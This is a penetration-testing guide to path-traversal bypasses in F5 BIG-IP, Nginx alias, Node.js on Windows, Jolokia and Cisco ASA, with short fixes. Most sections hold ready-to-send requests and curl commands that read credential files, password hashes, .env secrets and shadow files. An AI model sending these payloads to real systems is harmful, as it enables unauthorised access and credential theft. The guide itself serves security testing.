# Alternative Path Separator and Segment Traversal Bypass

## Overview

Traversal techniques exploiting interpretation gaps between stack components — proxies, web servers, app frameworks, OS APIs — each applying different normalization/parsing. Beyond classic `../`: unconventional chars (`..;/`, `!`) or platform constructs (Windows device names, UNC) passing sanitization but resolving to traversals in backend.

Common in:
- Reverse proxy setups where proxy/backend parse semicolons or trailing slashes differently
- Java management endpoints using non-standard delimiters
- Network appliances with auth based on path prefix not resolved path
- Node.js on Windows using `path.join()` with UNC base

---

## Indicators of Vulnerability

- Mgmt/admin interface exposed (443, 8080, 8443) with product banners
- Nginx `alias` directive without matching trailing-slash convention
- `/jolokia/` returning JSON `"status":200` (unauth Jolokia)
- Network appliance UI with `/+CSCOE+/` or `/+CSCOU+/` (Cisco ASA/FTD)
- Node.js file-serving with `path.join()` + UNC base on Windows
- HTTP 200 for `..;/`, `!`, device-name prefixes where 403/404 expected

---

## Variant 1: `..;/` Reverse Proxy Interpretation Gap (F5 BIG-IP → Java Servlet)

F5 BIG-IP TMUI runs Tomcat behind reverse proxy. Proxy treats `..;` as opaque segment. Java backend treats `;` as path-parameter delimiter: strips `;` to next `/` → bare `..` = parent traversal. Proxy ACL restricting `/tmui/` bypassed.

Applies to any Tomcat/Jetty/WildFly behind proxy not normalizing semicolons.

**CVE:** CVE-2020-5902 (CVSS 9.8 Critical)

```http
GET /..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd HTTP/1.1
Host: target.example.com
# Proxy sees /..;/tmui/... — no ACL match, passes through
# Tomcat strips ;/tmui/... leaving /../tmui/locallb/workspace/fileRead.jsp
# fileRead.jsp serves unauthenticated
```

### High-Value Files on BIG-IP

| File | Content |
|------|---------|
| `/etc/passwd` | User list |
| `/etc/hosts` | Internal hostnames |
| `/config/bigip.conf` | Virtual server, pool, iRule config |
| `/config/bigip_user.conf` | Local accounts + password hashes |
| `/var/log/ltm` | Load-balancer logs |

---

## Variant 2: Nginx `alias` Trailing-Slash Directory Escape

Nginx `alias` = string substitution, not path-level resolution. Mismatched trailing-slash or raw `../` forwarded → traversal escapes alias root.

```nginx
location /assets/ {
    alias /home/app-deploy/public/;
    # /assets/../build.sbt resolves to /home/app-deploy/build.sbt
    # Outside intended public/ directory
}
```

```bash
curl --path-as-is 'https://target.example.com/assets/../build.sbt'
curl --path-as-is 'https://target.example.com/assets/../.git/config'
```

### High-Value Targets

| Path | Content |
|------|---------|
| `../.git/config` | Repo remotes, branch info |
| `../build.sbt` / `../pom.xml` / `../package.json` | Build config, dep versions |
| `../.env` | Env secrets |
| `../conf/application.conf` | Framework secrets, DB creds |

**Fix:**
```nginx
if ($request_uri ~ "\.\./") { return 404; }
```
Or use `root` instead of `alias`, ensure trailing-slash consistency.

---

## Variant 3: Node.js Windows UNC Path Device-Name Prefix Stripping

Windows reserved device names (`CON`, `PRN`, `AUX`, `NUL`, `COM1`–`COM9`, `LPT1`–`LPT9`) get special path-resolution treatment. CVE-2025-27210 patched `path.normalize()`, but UNC base via `path.join()` still strips prefix:

```javascript
const path = require('path');

// FIXED (regular path) — CVE-2025-27210
path.normalize('CON:../../secret.txt');
// => '.\\CON:..\\..\\secret.txt'

// VULNERABLE (UNC path via path.join)
path.join('\\\\server\\share\\uploads', 'CON:../../secret.txt');
// => '\\server\\share\\secret.txt'  (escaped uploads!)
```

**CVE:** CVE-2025-27210

```javascript
function serveFile(userDir, requestedFile) {
    const safePath = path.join(userDir, requestedFile);
    return fs.readFileSync(safePath);
}

serveFile('\\\\server\\public\\uploads', 'CON:../../../private/passwords.txt');
// Reads: \\server\private\passwords.txt
```

Applicable: `CON`, `PRN`, `AUX`, `NUL`, `COM1`–`COM9`, `LPT1`–`LPT9`, superscript Unicode variants.

Use Caido Replay or `curl --path-as-is` — browsers/default curl may normalize.

---

## Variant 4: Jolokia `!` MBean Path Separator (Java JMX)

Jolokia HTTP-to-JMX bridge exposes MBeans via paths. Argument segment: Jolokia parses `!` as dir separator → inject FS paths using `!` instead of `/`. Standard filters block `/`, `\`, `%2f`, `%5c`, `../` but miss `!`.

`DiagnosticCommand` MBean unauth by default → unauth LFI in single GET.

```http
GET /jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/etc!/passwd HTTP/1.1
Host: target.example.com
# Each ! replaces / in target path
```

```http
GET /jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/etc!/crontab HTTP/1.1
Host: target.example.com
```

### Target Paths (Using `!`)

```
!/etc!/passwd
!/etc!/shadow
!/etc!/crontab
!/etc!/hosts
!/proc!/self!/environ
!/proc!/self!/cmdline
!/opt!/tomcat!/conf!/tomcat-users.xml
!/opt!/jolokia!/conf!/jolokia.xml
```

**Detection:**
1. Probe `/jolokia/` — `200 OK` JSON `"status":200` = unauth
2. `/jolokia/list` for `com.sun.management:type=DiagnosticCommand`
3. LFI payload — `root:x:0:0` confirms

**Remediation:** Disable unauth Jolokia; restrict `DiagnosticCommand` in `jolokia-access.xml`; whitelist MBean ops.

---

## Variant 5: Network Appliance Auth Boundary Path Prefix Bypass (Cisco ASA)

Cisco ASA/FTD URL prefixes for auth zones:
- `/+CSCOU+/` — unauth (outside)
- `/+CSCOE+/` — auth (inside)

ACL evaluated against initial prefix. Start unauth zone, `/../` up, descend into auth zone. **CVE:** CVE-2018-0296

```http
GET /+CSCOU+/../+CSCOE+/files/file_list.json?path=%2bCSCOE%2b HTTP/1.1
Host: target.example.com
# ACL checks /+CSCOU+/ — allowed
# Resolves to /+CSCOE+/files/file_list.json — auth endpoint served without creds
```

```bash
curl -sk "https://target.example.com/+CSCOU+/../+CSCOE+/files/file_list.json?path=%2bCSCOE%2b"
```

**Affected:** ASA 5500/5500-X, ASA Services Module, ASA 1000V, ASAv, Firepower 2100/4100/9300, 3000 Series ISA, FTDv.

**Remediation:** Apply cisco-sa-20180606-asaftd. Restrict mgmt UI to trusted IPs.

---

## Validation

LFI variants (1, 2, 4): confirm with `/etc/passwd` first. Auth-bypass (3, 5): demonstrate access to auth-required resource.

**Variant 1 (BIG-IP):**
```http
GET /..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd HTTP/1.1
Host: target.example.com
```

**Variant 2 (Nginx alias):**
```bash
curl --path-as-is 'https://target.example.com/assets/../.git/config'
```

**Variant 4 (Jolokia):**
```http
GET /jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/etc!/passwd HTTP/1.1
Host: target.example.com
```

**Variant 5 (Cisco ASA):**
```bash
curl -sk "https://target.example.com/+CSCOU+/../+CSCOE+/files/file_list.json?path=%2bCSCOE%2b"
```

### Impact by Variant

| Variant | Severity | Impact |
|---------|----------|--------|
| BIG-IP `..;/` (CVE-2020-5902) | Critical (P1) | Unauth LFI → cred/config exposure; RCE chain |
| Nginx `alias` traversal | High (P2) | Source, secrets, `.git` exposure |
| Node.js UNC device-name (CVE-2025-27210) | Medium (P3) | File read escape on Windows |
| Jolokia `!` separator | High (P2) | Unauth LFI of any JVM-readable file |
| Cisco ASA `+CSCOU+/../+CSCOE+/` (CVE-2018-0296) | High (P2) | Unauth access to auth mgmt endpoints |

---

## Key Takeaways

1. **Proxy–backend gaps** (`..;/`): proxy/backend parse semicolons differently. Test `..;/` against Java apps behind proxy.
2. **Nginx `alias`**: text substitution not path validation. Use `--path-as-is` or Caido Replay raw mode.
3. **Windows Node.js UNC + device names**: `path.normalize()` patched; `path.join()` UNC not. Test `CON:../../`, `PRN:../../`, `AUX:../../`.
4. **Non-standard separators** (Jolokia `!`): filters focus on `/`, `\` — miss app-specific separators. ID backend path-parsing rules.
5. **Auth boundary tricks** (Cisco ASA): prefix-based ACL fragile when `/../` not normalized pre-check.
6. Variants 1, 4, 5 = single unauth GET. Prioritize on internet-exposed mgmt interfaces.
